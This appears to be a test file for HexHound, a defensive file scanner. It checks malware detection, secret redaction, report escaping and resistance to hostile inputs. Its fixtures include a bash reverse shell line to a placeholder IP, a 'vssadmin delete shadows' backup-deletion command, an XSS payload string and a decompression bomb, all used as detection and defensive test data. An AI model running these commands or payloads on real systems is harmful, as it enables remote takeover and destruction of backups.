def test_reverse_shell_script(scan):
    assert "Linux_Reverse_Shell" in scan("a.sh", "#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1")[1]


def test_limits_in_packages(tmp_path, monkeypatch):
    f = tmp_path / "a.tar.gz"
    f.write_bytes(tar({f"{i}.txt": "0" * 500 for i in range(10)}))
    for limits in ({"size": 1000}, {"files": 3}):
        monkeypatch.setattr(core, "Budget", lambda limits=limits: core_budget(**limits))
        report = core.analyze(f)
        assert report.incomplete and report.inner_files <= 3
    f.write_bytes(tar({"a.txt": "hello"})[:-20])
    assert core.analyze(f).incomplete


# ------------------------------------------------- files made to block the tool
@pytest.mark.parametrize("name,data", [
    ("a.pdf", b"%PDF-1.5\n" + b"stream\n" * 300_000),
    (".env", b"TOKEN" * 300_000),
    ("a.ovpn", b"<auth-user-pass>" * 100_000),
    ("a.docx", make_zip({"[Content_Types].xml": "x", "word/a.xml": "x", "word/_rels/a.rels": "<Relationship " * 300_000})),
    ("a.deb", deb({"./postinst": "curl " * 100_000})),
    ("a.gz", gzip.compress(b"\0" * 300_000_000, 1)),
    ("a.xz", bytes.fromhex("fd377a585a000004e6d6b446020021012800000070f8b80a0100")),
], ids=["pdf", "env", "vpn", "office", "script", "bomb", "memory"])
def test_hostile_files_do_not_block_the_analysis(tmp_path, name, data):
    f = tmp_path / name
    f.write_bytes(data)
    start = time.perf_counter()
    core.analyze(f)
    assert time.perf_counter() - start < 20


def test_damaged_files_never_stop_the_analysis(tmp_path):
    chance = random.Random(7)
    outlook = (ROOT / "tests" / "data" / "outlook.msg").read_bytes()
    seeds = [deb({"./postinst": "true"}), arch(), tar({"a": "b"}, "w:xz"), docx(), ods(), outlook,
             seven_zip({"a.txt": "x"}), message(files={"a.zip": make_zip({"b": "c"})}), shortcut("a", "b"),
             jar(A=java_class("a/B.c")), apk(LAUNCHER)]
    f = tmp_path / "a.bin"
    for _ in range(300):
        data = bytearray(chance.choice(seeds))
        for _ in range(chance.choice((1, 3, 10))):
            position = chance.randrange(len(data))
            data[position:position + chance.choice((0, 1, 4))] = chance.randbytes(chance.choice((1, 4)))
        f.write_bytes(data[:chance.randrange(1, len(data))] if chance.random() < 0.2 else data)
        render([core.analyze(f)])


# --------------------------------------------------------------- Outlook files
def test_outlook_message():
    report = core.analyze(ROOT / "tests" / "data" / "outlook.msg")
    places = {(x.key, x.location) for x in report.findings}
    assert report.file_type == "msg" and report.risk == "high" and not report.incomplete
    assert {("email.false_name", ""), ("email.false_link", ""), ("email.risky_attachment", ""),
            ("type.double_extension", "invoice.pdf.exe"), ("email.not_verified", "Fwd.eml"),
            ("Deletes_Backups", "Fwd.eml > note.txt")} <= places


def test_damaged_outlook_message(tmp_path):
    f = tmp_path / "a.msg"
    f.write_bytes((ROOT / "tests" / "data" / "outlook.msg").read_bytes()[:3000])
    core.analyze(f)  # must not fail


# ------------------------------------------------------- passwords and keys
# Invented, and built in pieces so that nobody takes them for real ones.
RANDOM = "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7cF0hL3nR6"
KEY = "-----BEGIN " + "PRIVATE KEY-----\n" + (RANDOM * 5) + "\n-----END PRIVATE KEY-----"
CODES = "\n".join(f"{i}a3f{i}-{i}b7c{i}" for i in range(10))


def openssh_key(cipher):
    start = b"openssh-key-v1\0" + struct.pack(">I", len(cipher)) + cipher + b"\0" * 80
    return "-----BEGIN OPENSSH " + "PRIVATE KEY-----\n" + b64encode(start).decode() + "\n-----END"


@pytest.mark.parametrize("name,text,key", [
    ("export.csv", "type,name,url,email,username,password,note\nlogin,Shop,https://a.example,,ana,Hidden123,",
     "secrets.passwords"),
    ("chrome.csv", "name,url,username,password\nShop,https://a.example,ana,Hidden123", "secrets.passwords"),
    ("vault.json", '{"encrypted": false, "items": [{"login": {"password": "Hidden123"}}]}', "secrets.passwords"),
    ("server.key", KEY, "secrets.private_key"),
    ("account.json", '{"private_key": "' + KEY.replace("\n", "\\n") + '"}', "secrets.private_key"),
    ("id_ed25519", openssh_key(b"none"), "secrets.private_key"),
    ("notes.txt", "token: " + "gh" + "p_" + RANDOM, "secrets.token"),
    (".env", "DB_PASSWORD=Hidden123", "secrets.settings"),
    ("home.ovpn", "client\n<auth-user-pass>\nana\nHidden123\n</auth-user-pass>", "secrets.settings"),
    ("github-recovery-codes.txt", CODES, "secrets.recovery_codes"),
    ("codes.txt", "These are your backup codes\n" + CODES, "secrets.recovery_codes"),
])
def test_exposed_secrets_are_found_but_never_shown(tmp_path, capsys, name, text, key):
    f = tmp_path / name
    f.write_text(text)
    report = core.analyze(f)
    assert key in {x.key for x in report.findings} and report.exposed and report.risk == "low"
    ui.show_report(report, verbose=True)
    output = capsys.readouterr().out + core.to_json([report]) + render([report])
    assert "Hidden123" not in output and RANDOM not in output and CODES[:11] not in output


@pytest.mark.parametrize("name,text", [
    ("sales.csv", "name,price\nBread,1"),
    ("empty.csv", "url,username,password\nhttps://a.example,ana,"),
    ("locked.key", KEY.replace("PRIVATE", "ENCRYPTED PRIVATE")),
    ("id_ed25519", openssh_key(b"aes256-ctr")),
    ("public.pem", KEY.replace("PRIVATE", "PUBLIC")),
    ("guide.md", "Set ghp_" + "x" * 36 + " and -----BEGIN PRIVATE KEY-----"),
    (".env.example", "DB_PASSWORD=Hidden123"),
    (".env", "DB_PASSWORD=changeme123\nDEBUG=1"),
    ("backup codes.md", "How to print your backup codes."),
])
def test_normal_texts_are_not_exposed(scan, name, text):
    assert not any(k.startswith("secrets.") for k in scan(name, text)[1])


def test_summary_counts_exposed_and_skipped_files(tmp_path, monkeypatch):
    target = tmp_path / "f"
    target.mkdir()
    (target / "a.txt").write_text("fine")
    (target / "b.csv").write_text("url,username,password\na.example,ana,Hidden123")
    (target / "big.iso").write_bytes(b"0" * 2000)
    monkeypatch.setattr(core, "MAX_SIZE", 1000)
    page = tmp_path / "r.html"
    console = Console()
    monkeypatch.setattr(ui.out, "width", 400)  # long temporary paths must not be split between lines
    with ui.out.capture() as capture:
        console.onecmd(f'analyze "{target}"')
    output = " ".join(capture.get().split())
    assert "Not analyzed: 1 file(s)" in output and "big.iso" in output and "plain text: 1" in output
    assert output.index("b.csv") < output.index("a.txt")
    console.onecmd(f'export "{page}"')
    content = page.read_text(encoding="utf-8")
    assert "big.iso" in content and "Not analyzed: 1" in content and "exposed" in content


# --------------------------------------------------------------- trusted files
def test_trusted_file(tmp_path, capsys):
    f = tmp_path / "a.txt"
    f.write_text(EICAR)
    console = Console()
    console.onecmd(f'analyze "{f}"')
    console.onecmd("trust 1")
    capsys.readouterr()
    console.onecmd("show 1")
    output = capsys.readouterr().out
    assert "RISK: TRUSTED" in output and "found by HexHound: HIGH" in output
    report = core.analyze(f)
    assert report.trusted and report.risk == "high" and report.to_dict()["trusted"]
    assert "TRUSTED" in render([report])
    f.write_text(EICAR + " ")
    assert not core.analyze(f).trusted
    console.onecmd("untrust 1")
    assert not console.reports[0].trusted and not trust.load()


def test_trust_from_the_command_line(folder):
    assert run(folder, "--trust").returncode == 2 and not trust.load()
    assert run(folder / "c.txt", "--trust").returncode == 2
    assert run(folder / "c.txt").returncode == 0
    output = run(folder, "--no-banner").stdout
    assert "Trusted by you: 1" in output and output.count("SHA-256:") == 1
    archive = folder / "x.zip"
    archive.write_bytes(make_zip({"c.txt": EICAR}))
    assert run(archive).returncode == 2  # the trust does not count inside other files


def test_known_malware_cannot_be_trusted(tmp_path, monkeypatch, capsys):
    f = tmp_path / "a.txt"
    f.write_text("x")
    known = detectors.Finding("critical", "reputation", "reputation.known", {"family": "Test"})
    monkeypatch.setitem(core.MODULES, "reputation", lambda sample: [known])
    console = Console(online=True)
    console.onecmd(f'analyze "{f}"')
    console.onecmd("trust 1")
    assert not trust.load()
    trust.add(console.reports[0].sha256, "a.txt")
    assert not core.analyze(f, online=True).trusted


def test_damaged_trust_list_is_not_replaced(tmp_path):
    path = i18n.config_file().with_name("trusted.json")
    path.parent.mkdir(parents=True)
    path.write_text("broken")
    assert trust.load() == {}
    with pytest.raises(ValueError):
        trust.add("0" * 64, "a")
    assert path.read_text() == "broken"


# ------------------------------------------------------------------- languages
def fields(text):
    return {name for _, name, _, _ in string.Formatter().parse(text) if name}


def test_languages_have_the_same_texts():
    for catalog in (i18n.TEXTS, i18n.FINDINGS, i18n.COMMANDS):
        for language in i18n.LANGUAGES:
            assert catalog[language].keys() == catalog["en"].keys()
    for key, text in i18n.TEXTS["en"].items():
        assert fields(text) == fields(i18n.TEXTS["pt"][key]), key
    for key, texts in i18n.FINDINGS["en"].items():
        for english, portuguese in zip(texts, i18n.FINDINGS["pt"][key], strict=True):
            assert fields(english) == fields(portuguese) and bool(english) == bool(portuguese), key


def test_every_key_in_the_code_exists():
    code = "".join(f.read_text(encoding="utf-8") for f in (ROOT / "hexhound").glob("*.py"))
    code = code.replace((ROOT / "hexhound" / "i18n.py").read_text(encoding="utf-8"), "")
    prefixes = "|".join(core.MODULES)
    used = set(re.findall(rf'"((?:{prefixes})\.\w+)"', code))
    assert used == i18n.FINDINGS["en"].keys()
    assert set(re.findall(r'\bt\("([\w.]+)"', code)) <= i18n.TEXTS["en"].keys()
    assert all(f"module.{m}" in i18n.TEXTS["en"] for m in core.MODULES)
    assert all(f"file.{label}" in i18n.TEXTS["en"] for label in detectors.ODF_LABELS.values())


def test_every_rule_is_translated():
    rules = detectors.list_rules()
    assert len(rules) == 12
    for name, _, meta in rules:
        languages = {field: {k[-2:] for k in meta if k.startswith(field)} for field in ("title", "description", "advice")}
        assert languages["title"] == languages["description"] == set(i18n.LANGUAGES), name
        assert languages["advice"] in (set(), set(i18n.LANGUAGES)), name


def test_language_detection(monkeypatch):
    for name in ("LC_ALL", "LC_MESSAGES"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("LANG", "pt_PT.UTF-8")
    assert i18n.detect_language() == "pt"
    monkeypatch.setenv("LANG", "en_US.UTF-8")
    assert i18n.detect_language() == "en"
    i18n.set_language("pt", save=True)
    assert i18n.detect_language() == "pt"
    i18n.config_file().write_text("broken")
    assert i18n.detect_language() == "en"


# --------------------------------------------------------------------- console
def test_console(tmp_path, capsys):
    f = tmp_path / "with space.txt"
    f.write_text(EICAR)
    console = Console()
    console.onecmd(f'analyse "{f}"')
    console.onecmd("disable yara")
    console.onecmd(f'analyze "{f}"')
    assert [r.risk for r in console.reports] == ["high", "low"]
    console.onecmd(f'export "{tmp_path / "r.json"}"')
    assert len(json.loads((tmp_path / "r.json").read_text(encoding="utf-8"))) == 2
    for command in ("help", "modules", "rules", "history", "show 1", "show 9", "online off", "xyz"):
        assert not console.onecmd(command)
    assert console._split(r"C:\temp\a.exe") == [r"C:\temp\a.exe"]
    assert console.onecmd("exit")


def test_switching_language_translates_past_reports(tmp_path, capsys):
    f = tmp_path / "a.txt"
    f.write_text(EICAR)
    console = Console()
    console.onecmd(f'analyze "{f}"')
    assert "EICAR test file" in capsys.readouterr().out
    console.onecmd("lang pt")
    console.onecmd("ver 1")
    output = capsys.readouterr().out
    assert "Ficheiro de teste EICAR" in output and "RISCO: ALTO" in output
    console.onecmd("desligar tipo")
    assert "type" not in console.active
    console.onecmd("idioma en")
    console.onecmd("show 1")
    assert "RISK: HIGH" in capsys.readouterr().out


def test_every_command_works_in_every_language():
    for commands in i18n.COMMANDS.values():
        for command, (usage, _) in commands.items():
            assert getattr(Console, "do_" + usage.split()[0]) is getattr(Console, "do_" + command)


# --------------------------------------------------------- folders and reports
@pytest.fixture
def folder(tmp_path):
    target = tmp_path / "private folder"
    (target / "sub").mkdir(parents=True)
    (target / "a.txt").write_text("fine")
    (target / "b.txt").write_text("vssadmin delete shadows")
    (target / "c.txt").write_text(EICAR)
    (target / "sub" / "d.txt").write_text("fine")
    return target


def test_ranking_puts_riskiest_first(folder, capsys):
    console = Console()
    console.onecmd(f'analyze -r "{folder}"')
    lines = [line for line in capsys.readouterr().out.splitlines() if re.match(r"\d ", line)]
    assert [line.split()[:2] for line in lines[:3]] == [["3", "HIGH"], ["2", "MEDIUM"], ["1", "LOW"]]
    assert len(console.reports) == 4
    console.onecmd("show 3")
    assert "EICAR_Test" in capsys.readouterr().out


def test_folder_shows_only_risky_files_in_full(folder):
    result = run(folder, "--no-banner")
    assert result.returncode == 2
    assert result.stdout.count("SHA-256:") == 2 and "Riskiest first" in result.stdout
    assert run(folder, "--no-banner", "-v").stdout.count("SHA-256:") == 3


@pytest.mark.parametrize("language,title,reason", [("en", "HexHound report", "Deletes Windows backups"),
                                                   ("pt", "Relatório do HexHound", "Apaga cópias")])
def test_html_report(folder, tmp_path, language, title, reason):
    page = tmp_path / "r.html"
    assert run(folder, "-r", "--html", page, "--lang", language).returncode == 2
    content = page.read_text(encoding="utf-8")
    assert title in content and reason in content
    assert content.index("c.txt") < content.index("b.txt") < content.index("a.txt")
    assert "private folder" not in content  # folders of the user stay out of a report made to be shared


def test_html_report_neutralizes_the_sample(tmp_path):
    attack = '<img src=x onerror=alert(1)>"\'<script>'
    link = f'<draw:floating-frame xlink:href="http://example.com/{attack.replace(chr(34), "")}"/>'
    f = tmp_path / "a.zip"
    f.write_bytes(make_zip({f"{attack}.pdf.exe": "x", "b.ods": ods(link.replace("'", ""))}))
    report = core.analyze(f)
    report.path = str(tmp_path / f"{attack}.zip")
    content = render([report])
    assert "&lt;script&gt;" in content and "&lt;img" in content
    tags = set(re.findall(r"<([a-z0-9]+)", content.split("</style>")[1]))
    assert not tags & {"img", "script", "iframe", "link", "object"}
    links = re.findall(r'(?:src|href)="(?!#f)([^"]*)', content)
    assert links == [f"https://www.virustotal.com/gui/file/{report.sha256}"] and "default-src 'none'" in content


def test_second_opinion_link(tmp_path, capsys):
    f = tmp_path / "eicar.txt"
    f.write_text(EICAR)
    report = core.analyze(f)
    ui.show_report(report)
    assert report.lookup_url.endswith(report.sha256) and report.lookup_url in capsys.readouterr().out
    assert f'href="{report.lookup_url}"' in render([report])

    f.write_text("fine")
    report = core.analyze(f)
    ui.show_report(report)
    assert "virustotal" not in capsys.readouterr().out and report.lookup_url in render([report])


def test_no_second_opinion_link_for_exposed_secrets(tmp_path, capsys):
    f = tmp_path / "id_rsa"
    f.write_text("-----BEGIN RSA PRIVATE " + "KEY-----\n" + "A" * 200 + "\n-----END RSA PRIVATE " + "KEY-----\n")
    report = core.analyze(f)
    ui.show_report(report)
    assert report.exposed and not report.lookup_url
    assert "virustotal" not in (render([report]) + capsys.readouterr().out).lower()


def test_html_lists_many_low_files_only_in_the_table(tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("fine")
    assert render([core.analyze(f)] * 21).count("<section") == 1
    assert render([core.analyze(f)]).count("<section") == 1
    assert "<section" in render([])


def test_console_exports_html(folder, tmp_path, capsys):
    console = Console()
    console.onecmd(f'analyze "{folder}"')
    console.onecmd(f'export "{tmp_path / "r.html"}"')
    assert (tmp_path / "r.html").read_text(encoding="utf-8").startswith("<!DOCTYPE html>")


def test_html_never_overwrites_the_sample(tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("fine")
    assert run("x", "--html", f).returncode == 2 and run("--html", tmp_path / "r.html").returncode == 2
    assert f.read_text() == "fine"


# --------------------------------------------------------- watching a folder
def test_watcher_reports_only_finished_new_files(tmp_path):
    (tmp_path / "old.txt").write_text("old")
    watcher = watch.Watcher(tmp_path)
    assert watcher.poll() == []
    (tmp_path / "new.zip.part").write_text("half")
    (tmp_path / "new.zip").write_text("")
    assert watcher.poll() == watcher.poll() == []
    (tmp_path / "new.zip.part").replace(tmp_path / "new.zip")
    assert watcher.poll() == []  # it may still be growing
    (tmp_path / "new.zip").write_text("half and more")
    assert watcher.poll() == []
    assert watcher.poll() == [tmp_path / "new.zip"]
    assert watcher.poll() == []
    (tmp_path / "old.txt").write_text("changed later")
    watcher.poll()
    assert watcher.poll() == [tmp_path / "old.txt"]


def test_watcher_subfolders(tmp_path):
    (tmp_path / "sub").mkdir()
    plain, deep = watch.Watcher(tmp_path), watch.Watcher(tmp_path, recursive=True)
    (tmp_path / "sub" / "a.txt").write_text("x")
    plain.poll(), deep.poll()
    assert plain.poll() == [] and deep.poll() == [tmp_path / "sub" / "a.txt"]


def test_watch_warns_only_about_files_that_need_attention(tmp_path, monkeypatch, capsys):
    from hexhound import cli
    sent = []
    monkeypatch.setattr(watch, "notify", lambda *message: sent.append(message))

    def follow(folder, recursive, handle):
        for name, text in (("a.txt", "fine"), ("b.txt", EICAR)):
            (tmp_path / name).write_text(text)
            handle(tmp_path / name)
        handle(tmp_path / "gone.txt")
        raise KeyboardInterrupt

    monkeypatch.setattr(watch, "follow", follow)
    assert cli.watch_folder(tmp_path, False) == 0
    output = capsys.readouterr().out
    assert "a.txt" in output and output.count("SHA-256:") == 1
    assert len([m for m in sent if "b.txt" in m[1]]) == 1 and not any("a.txt" in m[1] for m in sent)
    with pytest.raises(i18n.HexHoundError):
        cli.watch_folder(tmp_path / "missing", False)


def test_notification_escapes_the_name(monkeypatch):
    calls = []
    monkeypatch.setattr(watch.shutil, "which", lambda name: "/usr/bin/notify-send")
    monkeypatch.setattr(watch.os, "name", "posix")
    monkeypatch.setattr(watch.subprocess, "run", lambda command, **_: calls.append(command))
    watch.notify("Title", '<a href="http://evil.example">x</a>')
    assert "<" not in calls[0][-1] and calls[0][-3] == "--"


# ------------------------------------------------------ large files and hashes
def test_large_files_still_get_their_hash(tmp_path, monkeypatch):
    f = tmp_path / "a.iso"
    f.write_bytes(b"0" * 2000)
    monkeypatch.setattr(core, "MAX_SIZE", 1000)
    with pytest.raises(i18n.HexHoundError, match=sha256(b"0" * 2000).hexdigest()):
        core.analyze(f)


def test_compare_with_a_published_hash(tmp_path):
    f = tmp_path / "a.iso"
    f.write_bytes(b"hello")
    good = sha256(b"hello").hexdigest()
    assert run(f, "--sha256", good.upper()).returncode == 0
    result = run(f, "--sha256", "0" * 64)
    assert result.returncode == 2 and "NOT match" in result.stderr
    assert run(f, "--sha256", "abc").returncode == 2


# ---------------------------------------------------------------- background
def test_background_service(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(background, "_systemctl", lambda *arguments: calls.append(arguments))
    monkeypatch.setattr(background, "command", lambda: ["/home/ana/bin/hexhound"])
    folder = tmp_path / "100% $new files"
    folder.mkdir()
    background.turn_on(folder, recursive=True)
    text = background.service_file().read_text(encoding="utf-8")
    assert 'ExecStart="/home/ana/bin/hexhound" "--no-banner" "--recursive" "--watch"' in text
    assert "100%% $$new files" in text and calls[-1] == ("restart", background.SERVICE)
    background.turn_off()
    background.turn_off()
    assert not background.service_file().exists()
    with pytest.raises(i18n.HexHoundError):
        background.turn_on(tmp_path / "missing")


def test_background_without_systemd(tmp_path, monkeypatch):
    monkeypatch.setattr(background.shutil, "which", lambda name: None)
    with pytest.raises(i18n.HexHoundError):
        background.turn_on(tmp_path)
    assert not background.service_file().exists()


# ------------------------------------------------------------------- desktop
def test_dolphin_menu(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path))
    monkeypatch.setattr(desktop, "command", lambda: ["/home/a b$/100%/hexhound"])
    path = desktop.install_menu()
    text = path.read_text(encoding="utf-8")
    assert path == tmp_path / "kio" / "servicemenus" / "hexhound.desktop"
    assert "Name=Analyze with HexHound" in text and "Name[pt]=Analisar com o HexHound" in text
    assert r'Exec="/home/a b\\$/100%%/hexhound" --no-banner --open -- %F' in text
    if os.name == "posix":
        assert os.access(path, os.X_OK)
    desktop.remove_menu()
    desktop.remove_menu()
    assert not path.exists()


def test_open_report(tmp_path, monkeypatch):
    opened = []
    monkeypatch.setenv("XDG_CACHE_HOME", str(tmp_path))
    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path))
    monkeypatch.setattr(desktop.webbrowser, "open", lambda address: opened.append(address) or True)
    for content in ("first", "second"):
        path, _ = desktop.open_report(content)
    assert path.read_text() == "second" and opened[0].startswith("file://")
    if os.name == "posix":
        assert path.stat().st_mode & 0o777 == 0o600


def test_rules_of_the_user(scan):
    folder = detectors.user_rules_dir()
    folder.mkdir(parents=True)
    (folder / "base.yar").write_text('rule Mine { meta: title = "My rule" strings: $a = "banana" condition: $a }')
    detectors._compile_rules.cache_clear()
    try:
        assert "Mine" in scan("a.txt", "a banana")[1] and scan("b.txt", EICAR)[0] == "high"
    finally:
        detectors._compile_rules.cache_clear()


# ---------------------------------------------------------------- command line
def run(*args):
    return subprocess.run([sys.executable, "-m", "hexhound", *map(str, args)], capture_output=True,
                          cwd=ROOT, encoding="utf-8", env=os.environ | {"LC_ALL": "en_US.UTF-8"})


def test_command_line(tmp_path):
    f = tmp_path / "e.txt"
    f.write_text(EICAR)
    english, portuguese = run(f, "--json", "-"), run(f, "--json", "-", "--lang", "pt")
    assert english.returncode == portuguese.returncode == 2
    first, second = json.loads(english.stdout)[0], json.loads(portuguese.stdout)[0]
    assert first["risk"] == second["risk"] == "high"
    assert first["findings"][0]["id"] == second["findings"][0]["id"] == "EICAR_Test"
    assert first["findings"][0]["title"] != second["findings"][0]["title"]


def test_command_line_help_and_errors(tmp_path):
    assert "usage: hexhound" in run("--help").stdout
    assert "uso: hexhound" in run("--help", "--lang", "pt").stdout
    assert run(tmp_path / "missing").returncode == 3
    assert run("--lang", "xx").returncode == 2
    assert run("--watch", tmp_path, "file").returncode == 2 and run("--watch", tmp_path / "missing").returncode == 3
    assert run("x", "-m", "nope").returncode == 2


# ----------------------------------------------- Windows programs and drivers
def pe_file(library="kernel32.dll", function="ExitProcess", subsystem=2, signer=None, extra=b"", imports=None):
    """A tiny Windows program that does nothing. imports is {library: [functions]}."""
    imports = imports or {library: [function]}
    unsigned = _build_pe(imports, subsystem, b"", extra)
    if not signer:
        return unsigned
    if callable(signer):
        header = 0x40 + 24
        digest = sha256(unsigned[:header + 64] + unsigned[header + 68:header + 144] + unsigned[header + 152:]).digest()
        signer = signer(digest)
    return _build_pe(imports, subsystem, signer, extra)


def _build_pe(imports, subsystem, signature, extra):
    tables = bytearray(20 * (len(imports) + 1))
    for number, (library, functions) in enumerate(imports.items()):
        pointers = []
        for function in functions:
            pointers.append(0x1000 + len(tables))
            tables += b"\0\0" + function.encode() + b"\0"
        name = 0x1000 + len(tables)
        tables += library.encode() + b"\0"
        tables += b"\0" * (-len(tables) % 8)
        table = 0x1000 + len(tables)
        tables += struct.pack(f"<{len(pointers) + 1}Q", *pointers, 0)
        struct.pack_into("<IIIII", tables, 20 * number, table, 0, 0, name, table)
    section = bytes(tables) + b"\0" * (-len(tables) % 0x200)
    directories = [(0, 0)] * 16
    directories[1] = 0x1000, 20 * (len(imports) + 1)
    if "mscoree.dll" in imports:
        directories[14] = 0x1000, 72
    end = 0x200 + len(section) + len(extra)
    if signature:
        directories[4] = end, len(signature) + 8
        extra += struct.pack("<IHH", len(signature) + 8, 0x200, 2) + signature
    optional = struct.pack("<HBBIIIII", 0x20B, 14, 0, 0, len(section), 0, 0, 0x1000)
    optional += struct.pack("<QIIHHHHHHIIIIHHQQQQII", 0x140000000, 0x1000, 0x200, 6, 0, 0, 0, 6, 0, 0, 0x3000, 0x200, 0,
                            subsystem, 0, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    optional += b"".join(struct.pack("<II", *d) for d in directories)
    headers = b"MZ".ljust(0x3C, b"\0") + struct.pack("<I", 0x40) + b"PE\0\0"
    headers += struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, len(optional), 0x22) + optional
    headers += b".rdata\0\0" + struct.pack("<IIIIIIHHI", len(section), 0x1000, len(section), 0x200, 0, 0, 0, 0, 0x40000040)
    return headers.ljust(0x200, b"\0") + section + extra


def signature(name, authority=None, program=b""):
    """Signature with a throwaway key, by the author himself or by an authority made up for the test."""
    from datetime import datetime, timedelta, timezone

    from cryptography import x509
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.primitives.serialization import Encoding, pkcs7

    def certificate(subject, issuer, key, issuer_key):
        now = datetime.now(timezone.utc)
        subject, issuer = (x509.Name([x509.NameAttribute(x509.NameOID.COMMON_NAME, n)]) for n in (subject, issuer))
        return (x509.CertificateBuilder().subject_name(subject).issuer_name(issuer).public_key(key.public_key())
                .serial_number(x509.random_serial_number()).not_valid_before(now)
                .not_valid_after(now + timedelta(days=1))
                .add_extension(x509.UnrecognizedExtension(x509.ObjectIdentifier("1.2.3.4"), program or b"-"), False).sign(issuer_key, hashes.SHA256()))

    key, authority_key = ec.generate_private_key(ec.SECP256R1()), ec.generate_private_key(ec.SECP256R1())
    if authority:
        chain = [certificate(name, authority, key, authority_key),
                 certificate(authority, authority, authority_key, authority_key)]
    else:
        chain = [certificate(name, name, key, key)]
    return pkcs7.serialize_certificates(chain, Encoding.DER)


@pytest.mark.parametrize("options,risk,key", [
    ({}, "low", "pe.unsigned"),
    ({"signer": ("Example Ltd", "Example Authority")}, "low", "pe.signed_by"),
    ({"signer": ("Example",)}, "low", "pe.self_signed"),
    ({"signer": signature("Example Ltd", "Example Authority")}, "medium", "pe.false_signature"),
    ({"signer": b"damaged!"}, "medium", "pe.broken_signature"),
    ({"library": "ntoskrnl.exe", "subsystem": 1}, "low", "pe.driver_unsigned"),
    ({"library": "ntoskrnl.exe", "subsystem": 1, "signer": ("Example Ltd", "Example Authority")}, "low", "pe.signed_by"),
    ({"library": "ntoskrnl.exe", "subsystem": 1, "signer": ("TestCert someone",)}, "medium", "pe.driver_self_signed"),
])
@pytest.mark.filterwarnings("error")
def test_drivers_and_signatures(tmp_path, options, risk, key):
    if isinstance(options.get("signer"), tuple):
        options = options | {"signer": lambda digest, names=options["signer"]: signature(*names, program=digest) + b"\0" * 5}
    f = tmp_path / "a.sys"
    f.write_bytes(pe_file(**options))
    report = core.analyze(f)
    keys = {x.key for x in report.findings}
    assert report.risk == risk and key in keys and not report.incomplete
    assert ("pe.driver" in keys) == ("library" in options)
    assert not {"pe.signed", "pe.signed_by", "pe.self_signed", "pe.unsigned", "pe.false_signature", "pe.broken_signature"} - {key} & keys


@pytest.mark.parametrize("signed", [False, True])
@pytest.mark.parametrize("build", [pytest.param(rar, marks=needs_bsdtar), seven_zip, make_zip])
def test_programs_that_extract_themselves(tmp_path, build, signed):
    f = tmp_path / "setup.exe"
    options = {"signer": lambda digest: signature("Example Ltd", "Example Authority", digest)} if signed else {}
    settings = b";!@Install@!UTF-8!;!@InstallEnd@!" if build is seven_zip else b""
    f.write_bytes(pe_file(extra=settings + build({"docs/a.txt": "fine", "bad.txt": EICAR}), **options))
    report = core.analyze(f)
    assert report.risk == "high" and report.inner_files == 2 and not report.incomplete
    assert any(x.key == "EICAR_Test" and x.location == "bad.txt" for x in report.findings)

    f.write_bytes(pe_file(extra=settings + build({"app.exe": pe_file(), "read.txt": "fine"}), **options))
    report = core.analyze(f)
    assert report.risk == "low" and "zip.self_extracting" in {x.key for x in report.findings}


def test_git_files_are_left_out_except_hooks_in_use(tmp_path):
    for name in ("a.txt", ".git/config", ".git/hooks/pre-commit", ".git/hooks/update.sample", "sub/.git/HEAD", ".gitignore"):
        f = tmp_path / "repo" / name
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text("fine")
    ignored = []
    files = core.list_files(tmp_path / "repo", True, ignored)
    assert {f.name for f in files} == {"a.txt", "pre-commit", ".gitignore"} and len(ignored) == 3
    result = run(tmp_path / "repo", "-r", "--no-banner")
    assert "3 internal Git file(s)" in result.stdout and str(tmp_path) not in result.stdout
    # Asked for directly, they are analyzed.
    assert len(core.list_files(tmp_path / "repo" / ".git", True)) == 3


KERNEL, SERVICES = "KERNEL32.dll", "ADVAPI32.dll"


@pytest.mark.parametrize("imports,text,key", [
    ({KERNEL: ["CreateProcessA"], "WS2_32.dll": ["socket"]}, b"cmd.exe", "pe.remote_commands"),
    ({KERNEL: ["CreateProcessW"], "WININET.dll": ["InternetOpenW"]}, "cmd.exe".encode("utf-16-le"), "pe.remote_commands"),
    ({KERNEL: ["Sleep"], SERVICES: ["CreateServiceA"], "WININET.dll": ["InternetOpenA"]}, b"", "pe.online_service"),
    ({KERNEL: ["CopyFileA", "GetModuleFileNameA"], SERVICES: ["CreateServiceA"]}, b"", "pe.installs_itself"),
    ({KERNEL: ["Sleep"]}, b"VBoxService.exe vmtoolsd.exe", "pe.avoids_analysis"),
    ({KERNEL: ["LoadLibraryA", "GetProcAddress"]}, b"", "pe.hidden_functions"),
    ({KERNEL: ["CreateProcessA"], "WS2_32.dll": ["socket"]}, b"", None),
    ({KERNEL: ["CreateProcessA"]}, b"cmd.exe", None),
    ({SERVICES: ["CreateServiceA"]}, b"", None),
    ({KERNEL: ["Sleep"]}, b"vmtoolsd.exe", None),
])
def test_what_programs_can_do(tmp_path, imports, text, key):
    names = {"pe.remote_commands", "pe.online_service", "pe.installs_itself", "pe.avoids_analysis", "pe.hidden_functions"}
    f = tmp_path / "a.exe"
    f.write_bytes(pe_file(imports=imports, extra=text))
    report = core.analyze(f)
    assert {x.key for x in report.findings} & names == ({key} if key else set())
    assert report.risk == ("medium" if key else "low") and not report.incomplete
    # The same program with a signature that is its own: still told, with less weight.
    f.write_bytes(pe_file(imports=imports, extra=text, signer=lambda d: signature("Example Ltd", "Example Authority", d)))
    assert core.analyze(f).risk == "low"


def test_program_hidden_in_resources(tmp_path, monkeypatch):
    class Entry:
        def __init__(self, **values):
            self.name, self.id = None, 101
            self.__dict__.update(values)

    inner = pe_file(imports={KERNEL: ["CreateProcessA"], "WS2_32.dll": ["socket"]}, extra=b"cmd.exe")
    data = b"-" * 100 + inner

    class Program:
        class DIRECTORY_ENTRY_RESOURCE:
            entries = [Entry(directory=type("D", (), {"entries": [Entry(data=type("L", (), {
                "struct": type("S", (), {"OffsetToData": 100, "Size": len(inner)})}))]}))]
